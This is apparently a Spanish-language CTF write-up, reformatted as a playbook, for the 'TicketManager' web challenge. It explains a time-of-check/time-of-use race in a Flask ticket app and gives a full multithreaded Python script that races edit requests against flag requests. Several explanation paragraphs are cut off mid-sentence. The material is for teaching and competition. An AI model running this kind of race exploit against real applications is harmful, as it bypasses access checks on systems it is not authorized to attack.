# TicketManager

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A3F1E3DFABA66E6F`
> Repository: CaliphalHounds/nnctf2025_writeups
> Original path: web/Ticket_Manager/solver/writeup.md
> Source: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/web/Ticket_Manager/solver/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Un gestor de tickets ligero y aparentemente inocente… Puedes guardar, editar y borrar tus textos como quieras. Fácil, ¿no? 🤔

## Concept

Un gestor de tickets ligero y aparentemente inocente… Puedes guardar, editar y borrar tus textos como quieras. Fácil, ¿no? 🤔

## Objective

Reproduce the documented solution for TicketManager and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Análisis de la vulnerabilidad
- Análisis de la vulnerabilidad (command 2)
- Explotación

## Tools

burpsuite, python

## Phases

### analysis: Análisis de la vulnerabilidad

El problema radica en cómo la aplicación consulta la base de datos. El flujo simplificado es el siguiente: La clave está en que se realizan dos consultas consecutivas (get_text) sobre el mismo ticket: 1. La primera vez se valida si el texto contiene "flag". 2. La segunda vez se utiliza ese mismo texto como clave para recuperar la flag. La función get_text es: Este doble acceso a la base de datos abre la puerta a una race condition, ya que entre la primera y la segunda consulta el contenido puede

```python
entry = get_text(entry_id, user_id)
if entry:
    if "flag" not in entry.content:
        return flag_dict.get(get_text(entry_id, user_id).content, "Key not found")
    else:
        return "You are not allowed to retrieve the flag"
```

### analysis: Análisis de la vulnerabilidad (command 2)

El problema radica en cómo la aplicación consulta la base de datos. El flujo simplificado es el siguiente: La clave está en que se realizan dos consultas consecutivas (get_text) sobre el mismo ticket: 1. La primera vez se valida si el texto contiene "flag". 2. La segunda vez se utiliza ese mismo texto como clave para recuperar la flag. La función get_text es: Este doble acceso a la base de datos abre la puerta a una race condition, ya que entre la primera y la segunda consulta el contenido puede

```python
def get_text(entry_id, user_id):
    entry = TextEntry.query.filter_by(id=entry_id, user_id=user_id).first()
    db.session.refresh(entry)
    return entry
```

### analysis: Explotación

La idea es la siguiente: 1. Creamos un ticket con un contenido inicial que no contenga la palabra "flag" (para superar la primera comprobación, por ejemplo "flg"). 2. Justo después de pasar el primer if, pero antes de que se ejecute el segundo get_text, modificamos el ticket para que su contenido sí contenga "flag". 3. De esta forma, la validación inicial se supera, pero en la segunda consulta el contenido ya habrá cambiado, permitiéndonos acceder al diccionario flag_dict y recuperar la flag rea

```python
#!/usr/bin/python3
import sys
from requests import post, get

if len(sys.argv) != 4:
    print("Uso: python3 solver.py   ")
    print("Ejemplo: python3 solver.py http://example.com:5001 eyc2VyXc2VyXc2VyX.c2VyXc2VyXc2VyXc2VyX.c2VyXc2VyXc2VyX 3")
    sys.exit(1)

BASE_URL = sys.argv[1].rstrip("/")  # Asegura que no termine en "/"
# PONER COOKIE AQUI
token = <REDACTED_SECRET>

global_entry_id = sys.argv[3]

N = 10

# Communication with the app
def mod1(token):
  cookies = {"session": token}
  return post("{}/home".format(BASE_URL), cookies=cookies, data={"new_text_{}".format(global_entry_id):"flag","action":"modify_{}".format(global_entry_id)})

def get1(token):
  cookies = {"session": token}
  r = get("{}/flag?id={}".format(BASE_URL, global_entry_id), cookies=cookies)
  if "nnctf" in r.text:
    print(r.text)
  return r

def mod2(token):
  cookies = {"session": token}
  return post("{}/home".format(BASE_URL), cookies=cookies, data={"new_text_{}".format(global_entry_id):"flg","action":"modify_{}".format(global_entry_id)})

# Threads Classes
import threading
import time
class Get1(threading.Thread):
 def run(self):
    while True:
      try:
        get1(token)
      except:
        pass 

class Modi1(threading.Thread):
 def run(self):
    while True:
      try:
        mod1(token)
      except:
        pass

class Modi2(threading.Thread):
 def run(self): 
    while True:
      try:
        mod2(token)
      except:
        pass 

if __name__ == "__main__":
  t1 = []
  for _ in range(N):
    t1.append(Modi1())
    t1[-1].start()
    t1.append(Modi2())
    t1[-1].start()
    t1.append(Get1())
    t1[-1].start()
```

## Source

- Repository: `CaliphalHounds/nnctf2025_writeups`
- Path: `web/Ticket_Manager/solver/writeup.md`
- Commit: `6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692`
- URL: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/web/Ticket_Manager/solver/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
